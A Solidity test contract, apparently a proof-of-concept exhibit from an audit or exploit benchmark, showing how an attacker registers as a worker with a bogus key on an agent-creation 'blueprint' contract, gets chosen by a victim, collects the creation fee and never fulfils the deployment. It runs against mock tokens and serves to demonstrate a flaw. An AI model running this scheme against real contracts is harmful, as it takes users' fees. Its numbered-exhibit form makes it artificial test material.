// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_467_L00_r2 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC4);
    address constant VICTIM = address(0xB0B);
    uint256 constant COST = 100e18;

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundVictim() internal {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _assertAttackerRegistered() internal view {
        address[] memory workers = blueprint.getWorkerAddresses();
        bool found = false;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == ATTACKER) {
                found = true;
                break;
            }
        }
        assertTrue(found, "attacker not in worker list");
        assertEq(
            keccak256(blueprint.getWorkerPublicKey(ATTACKER)),
            keccak256(hex"deadbeef"),
            "attacker public key not stored"
        );
    }

    function _deploymentStatus(bytes32 requestID) internal view returns (uint8 status, address worker) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (status, worker) = abi.decode(ret, (uint8, address));
    }

    function exploit() internal override {
        _attacker(ATTACKER);
        _victim(VICTIM);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        _setupPayment();
        _fundVictim();

        // Attacker registers as a worker with an attacker-controlled key.
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"deadbeef");
        _assertAttackerRegistered();

        // Victim selects the attacker as private worker and pays the creation fee.
        uint256 balBefore = mockToken.balanceOf(VICTIM);
        vm.prank(VICTIM);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, "base64Proposal", ATTACKER, "serverURL", address(mockToken)
        );
        uint256 balAfter = mockToken.balanceOf(VICTIM);

        assertEq(balBefore - balAfter, COST, "victim did not pay creation fee");

        (uint8 status, address worker) = _deploymentStatus(requestID);
        assertEq(worker, ATTACKER, "request not assigned to attacker worker");
        assertEq(status, 2, "request not stuck in Pickup");

        // Attacker never submits proof or fulfills the deployment; victim's fee is unrecoverable.
        assertEq(blueprint.getDeploymentProof(requestID), "", "unexpected proof submitted");
    }
}
